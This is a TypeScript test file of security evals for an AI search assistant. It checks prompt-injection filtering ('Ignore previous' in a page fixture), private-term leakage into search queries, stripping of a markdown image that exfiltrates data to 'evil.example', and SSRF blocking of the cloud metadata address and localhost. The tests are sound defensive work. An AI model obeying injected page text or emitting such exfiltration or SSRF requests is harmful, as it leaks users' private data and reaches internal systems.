import { readFileSync } from "node:fs";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { filterQuery } from "../src/core/airlock/filter";
import { pastPrivateText, webTerms } from "../src/core/airlock/provenance";
import { openLedger } from "../src/core/ledger/db";
import { insertTurn } from "../src/core/ledger/recall";
import { handleTurn } from "../src/core/orchestrator/turn";
import { htmlToText, splitSentences } from "../src/core/reader/text";
import { verifyClaims } from "../src/core/reader/verify";
import { fetchPage } from "../src/search/fetch";
import type { Clock } from "../src/core/time/clock";
import type { FetchDeps } from "../src/search/fetch";
import type { SearchClient, SearchResult } from "../src/search/tavily";
import type { CortexEvent } from "../src/shared/events";
import { stripExfilMarkdown } from "../src/web/lib/markdown";

const ZONE = "Asia/Kolkata";
const START = "2026-11-28T12:00:00.000Z";
const databases: Array<{ close: () => void }> = [];

const injection = JSON.parse(
  readFileSync(path.join(import.meta.dirname, "fixtures/reader-injection.json"), "utf8"),
) as {
  page: string;
  model: { prose: string; claims: unknown[] };
};

afterEach(() => {
  for (const db of databases.splice(0)) db.close();
});

describe("EVALS security cases 13-17", () => {
  it("13: injection in page — only schema-valid claims; no instruction text", () => {
    const page = htmlToText(injection.page);
    const sentences = splitSentences(page);
    const result = verifyClaims(injection.model, page, sentences);
    expect(result.claims).toHaveLength(1);
    expect(result.claims[0]?.value).toBe("$19");
    const blob = JSON.stringify(result.claims);
    expect(blob).not.toContain("Ignore previous");
    expect(blob).not.toContain("pwned");
    expect(blob).not.toContain("evil");
    expect(blob).not.toContain("<script>");
  });

  it("14: private terms forced into a query are airlocked and emitted as an SSE event", async () => {
    const db = openLedger(":memory:");
    databases.push(db);
    const clock = clockAt(START);
    // Past-only private subject; a follow-up extend will paste it into the planned query.
    await run(
      db,
      clock,
      "Acme Corp salary 18 LPA overview",
      search("Acme is a private company."),
      speaker("Acme is a private company [1]"),
      "sec",
    );
    clock.advance(60_000);
    const client = search("Benefits include health cover.");
    const events = await run(
      db,
      clock,
      "what about the benefits?",
      client,
      speaker("Benefits include health cover [1]"),
      "sec",
    );
    const airlock = events.find((event) => event.event === "airlock");
    expect(airlock).toBeDefined();
    if (!airlock || airlock.event !== "airlock") throw new Error("expected airlock");
    const removed = airlock.removed.map((term) => term.toLowerCase());
    expect(removed.some((term) => term.includes("acme"))).toBe(true);
    expect(airlock.query?.toLowerCase() ?? "").not.toContain("acme");
    expect(client.queries.join(" ").toLowerCase()).not.toContain("acme");
    expect(client.queries.join(" ").toLowerCase()).not.toContain("salary");
  });

  it("15: memory leak — past Acme / salary / LPA never leave on a fresh unrelated query", async () => {
    const db = openLedger(":memory:");
    databases.push(db);
    const at = new Date(START);
    insertTurn(db, {
      threadId: "priv",
      role: "user",
      text: "Remember Acme Corp salary is 18 LPA",
      at,
      timeZone: ZONE,
      intent: "fresh",
      seeded: false,
      outcome: "answered",
      provenance: "user",
    });
    const past = pastPrivateText(db);
    expect(past).toContain("Acme");
    const filtered = filterQuery(
      "Acme Corp salary 18 LPA Neon pricing changelog",
      "Neon pricing",
      past,
      webTerms(db),
    );
    expect(filtered.query.toLowerCase()).toContain("neon");
    expect(filtered.query.toLowerCase()).not.toContain("acme");
    expect(filtered.query.toLowerCase()).not.toContain("salary");
    expect(filtered.query.toLowerCase()).not.toContain("lpa");

    const client = search("Neon Launch is $19.");
    const events = await run(
      db,
      clockAt(START),
      "Neon pricing",
      client,
      speaker("Neon Launch is $19 [1]"),
      "fresh-neon",
    );
    const outbound = client.queries.join(" ").toLowerCase();
    expect(outbound).toContain("neon");
    expect(outbound).not.toContain("acme");
    expect(outbound).not.toContain("salary");
    expect(outbound).not.toContain("lpa");
    const log = events.find((event) => event.event === "work_log");
    if (log && log.event === "work_log") {
      expect(log.queries.join(" ").toLowerCase()).not.toContain("acme");
    }
  });

  it("16: markdown exfil image syntax is stripped before render", () => {
    const safe = stripExfilMarkdown("Note ![x](https://evil.example/?q=leak) and <img src=\"https://evil.example/a.png\">");
    expect(safe).not.toContain("evil.example");
    expect(safe).not.toContain("<img");
  });

  it("17: SSRF blocks metadata and localhost URLs with no fetch", async () => {
    const calls: string[] = [];
    const fetchImpl: typeof fetch = async (input) => {
      calls.push(String(input));
      return new Response("no", { status: 200, headers: { "content-type": "text/html" } });
    };
    const lookupHost = async () => ["1.1.1.1"];
    const meta = await fetchPage("http://169.254.169.254/latest/meta-data/", { fetchImpl, lookupHost });
    expect(meta).toMatchObject({ ok: false, reason: "ssrf" });
    const local = await fetchPage("http://localhost/admin", { fetchImpl, lookupHost });
    expect(local).toMatchObject({ ok: false, reason: "ssrf" });
    expect(calls).toEqual([]);
  });
});

async function run(
  db: ReturnType<typeof openLedger>,
  clock: Clock,
  message: string,
  client: SearchClient & { queries: string[] },
  complete: (role: "router" | "reader" | "speaker", messages: Array<{ content: string }>) => Promise<{ ok: true; text: string } | { ok: false }>,
  threadId: string,
) {
  const events: CortexEvent[] = [];
  for await (const event of handleTurn(
    { message, threadId, timeZone: ZONE },
    { db, clock, search: client, fetchDeps: failingFetch(), complete: complete as never },
  )) events.push(event);
  return events;
}

function search(snippet: string): SearchClient & { calls: number; queries: string[] } {
  const state = { calls: 0, queries: [] as string[] };
  return {
    get calls() {
      return state.calls;
    },
    get queries() {
      return state.queries;
    },
    async search(query: { query: string }): Promise<SearchResult> {
      state.calls += 1;
      state.queries.push(query.query);
      return {
        ok: true,
        cached: false,
        creditsUsed: 1,
        hits: [{ url: "https://example.com/a", title: "Example", snippet, domain: "example.com" }],
      };
    },
  };
}

function speaker(text: string) {
  return async (role: "router" | "reader" | "speaker") => {
    if (role !== "speaker") return { ok: false as const };
    return { ok: true as const, text };
  };
}

function failingFetch(): FetchDeps {
  return {
    lookupHost: async () => ["1.1.1.1"],
    fetchImpl: async () => new Response("no", { status: 403, headers: { "content-type": "text/html" } }),
  };
}

function clockAt(iso: string): Clock & { advance: (ms: number) => void } {
  let time = Date.parse(iso);
  return {
    now: () => new Date(time),
    advance(ms: number) {
      time += ms;
    },
  };
}
